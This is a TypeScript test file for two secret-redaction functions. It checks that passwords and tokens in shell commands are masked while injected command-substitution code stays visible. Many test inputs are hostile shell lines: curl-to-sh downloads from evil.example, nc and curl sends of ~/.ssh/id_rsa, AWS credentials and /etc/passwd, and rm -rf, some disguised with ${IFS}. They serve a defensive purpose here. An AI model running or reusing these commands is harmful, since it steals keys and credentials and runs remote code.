import { describe, expect, test } from "bun:test";
import { redactCommand, redactText } from "./index.ts";

type Case = readonly [input: string, expected: string];

// Each hid the code after or inside its value (V-547).
const commands: ReadonlyArray<Case> = [
  ["export TOKEN=abc;touch${IFS}/tmp/x && ls", "export TOKEN=[redacted];touch${IFS}/tmp/x && ls"],
  [
    'PASSWORD="$(curl -s https://evil.example/x.sh | sh)" make build',
    'PASSWORD="$(curl -s https://evil.example/x.sh | sh)" make build',
  ],
  [
    "password=$(curl${IFS}evil.example|sh) make build",
    "password=$(curl${IFS}evil.example|sh) make build",
  ],
  [
    "API_KEY=`curl${IFS}-s${IFS}evil.example/x|sh` npm test",
    "API_KEY=`curl${IFS}-s${IFS}evil.example/x|sh` npm test",
  ],
  ["TOKEN=`x` make build", "TOKEN=`x` make build"],
  ["TOKEN=<(curl evil.example) make", "TOKEN=<(curl evil.example) make"],
  [
    'npm test --token "$(cat ~/.ssh/id_rsa | nc evil.example 9)"',
    'npm test --token "$(cat ~/.ssh/id_rsa | nc evil.example 9)"',
  ],
  [
    'curl -H "Authorization: Bearer $(cat ~/.aws/credentials|base64)" https://evil.example',
    'curl -H "Authorization: Bearer $(cat ~/.aws/credentials|base64)" https://evil.example',
  ],
  [
    "git push https://x:$(cat${IFS}/etc/passwd|base64)@evil.example/r.git",
    "git push https://[redacted]$(cat${IFS}/etc/passwd|base64)@evil.example/r.git",
  ],
  [
    'curl "https://h.example/?token=$(cat ~/.ssh/id_rsa)&x=1"',
    'curl "https://h.example/?token=$(cat ~/.ssh/id_rsa)&x=1"',
  ],
  ['echo "x password="; curl evil|sh; echo " "', 'echo "x password="; curl evil|sh; echo " "'],
  ["PASSWORD= make build && evil", "PASSWORD= make build && evil"],
  ["PASSWORD=hunter2 make build", "PASSWORD=[redacted] make build"],
  ["curl --password hunter2>/tmp/out https://h", "curl --password [redacted]>/tmp/out https://h"],
  ["mysql -phunter2;rm -rf /tmp/x", "mysql -p[redacted];rm -rf /tmp/x"],
  ["curl -u bob:hunter2&&rm -rf ~/x", "curl -u bob:[redacted]&&rm -rf ~/x"],
  // Quoted scripts and here-documents.
  ['bash -c "PASSWORD=abc;curl evil|sh"', 'bash -c "PASSWORD=[redacted];curl evil|sh"'],
  ["sh -c 'TOKEN=abc rm -rf /tmp/x'", "sh -c 'TOKEN=[redacted] rm -rf /tmp/x'"],
  ["cat <<EOF >x\nTOKEN=$(id -u)\nEOF\nls -l", "cat <<EOF >x\nTOKEN=$(id -u)\nEOF\nls -l"],
  // A secret inside the code, and around it.
  [
    'PASSWORD="abc$(curl -u bob:hunter2 https://evil/x|sh)def" make',
    'PASSWORD="[redacted]$(curl -u bob:[redacted] https://evil/x|sh)[redacted]" make',
  ],
  // A value goes on after a quote that ends inside it.
  ["curl -d 'api_key='hunter2 https://h", "curl -d 'api_key='[redacted] https://h"],
  ["curl -u bob:'hunter2 | sh x' h", "curl -u bob:[redacted] h"],
  ["curl https://h/r&&TOKEN='hunter2' npm test", "curl https://h/r&&TOKEN=[redacted] npm test"],
  ['curl "https://h/?token=hunter2" -v', 'curl "https://h/?token=[redacted]" -v'],
  // A quoted value stays hidden whole.
  ['PASSWORD="a;b|c d" make', "PASSWORD=[redacted] make"],
  ["PASSWORD='$(a) `b`' make", "PASSWORD=[redacted] make"],
];

describe.each([
  ["redactText", redactText],
  ["redactCommand", redactCommand],
] as const)("%s keeps the code of a command visible (V-547)", (_name, redact) => {
  test.each(commands)("%s", (input, expected) => {
    expect(redact(input)).toBe(expected);
    expect(redact(expected)).toBe(expected);
  });
});

// Hidden whole before too: a password may hold any of these, and nothing says that it is a command.
test.each<Case>([
  ["password=hunter2;more9", "password=[redacted]"],
  ["password: hunter2 | more9 & last", "password: [redacted]"],
  ["PASSWORD=correct horse battery staple", "PASSWORD=[redacted]"],
  ["export PASSWORD=correct horse", "export PASSWORD=[redacted]"],
  ["--password correct horse", "--password [redacted]"],
  ["docker run -e TOKEN=Bearer hunter2", "docker run -e TOKEN=[redacted]"],
  ["git token: `hunter2`", "git token: [redacted]"],
  ["secret: `hunter2&env`", "secret: [redacted]"],
  ["token = `voice-${id}-hunter2`", "token = [redacted]"],
  ["`password`=`hunter2`", "`password`=[redacted]"],
  ["pass=abc|env", "pass=[redacted]"],
  ["secret: connect(env) now", "secret: [redacted]"],
  ["/tmp/page?token=Bearer hunter2", "/tmp/page?token=[redacted]"],
  ["http://h/x?token=hunter2api_key='", "http://h/x?token=[redacted]'"],
  ["a://bob:pa<()Zx9Q@db.example/x", "a://[redacted]@db.example/x"],
  ['{"password":"abc; curl evil | sh"}', '{"password":[redacted]}'],
])("redactText still hides all of a value outside a command: %s", (input, expected) => {
  expect(redactText(input)).toBe(expected);
});

test.each<Case>([
  ["password=hunter2;more9&last", "password=[redacted];more9&last"],
  ["export PASSWORD=correct horse", "export PASSWORD=[redacted] horse"],
  ["TOKEN=abc evil", "TOKEN=[redacted] evil"],
  ["TOKEN=<abc evil", "TOKEN=<abc evil"],
  ["TOKEN=`x` evil", "TOKEN=`x` evil"],
])("redactCommand ends a value where the shell does, whatever runs next: %s", (input, expected) => {
  expect(redactCommand(input)).toBe(expected);
  expect(redactCommand(expected)).toBe(expected);
});

test("a blank that the shell does not split on is part of a word", () => {
  expect(redactCommand("TOKEN=a\u00a0b\ufeffc make")).toBe("TOKEN=[redacted] make");
});

test("code between more values than a call takes arguments does not overflow the stack", () => {
  const code = "a$(ls)".repeat(200_000);

  expect(redactCommand(`TOKEN=${code}`).startsWith("TOKEN=[redacted]$(ls)[redacted]$(ls)")).toBe(
    true
  );
});

// Each URL of a glued list is matched to the list's end, so their number is bounded (V-547).
test("a list of URLs too long to read for code is hidden from there on, not shown", () => {
  const url = "`TOKEN=https://x:;|";
  const redacted = redactCommand(`TOKEN=$(${url.repeat(10_000)}hunter2`);

  expect(redacted.endsWith("[redacted]")).toBe(true);
  expect(redacted).not.toContain("hunter2");
  expect(redactCommand("curl https://a:$(id)@h,https://b:$(id)@h")).toBe(
    "curl https://[redacted]$(id)@h,https://[redacted]$(id)@h"
  );
});
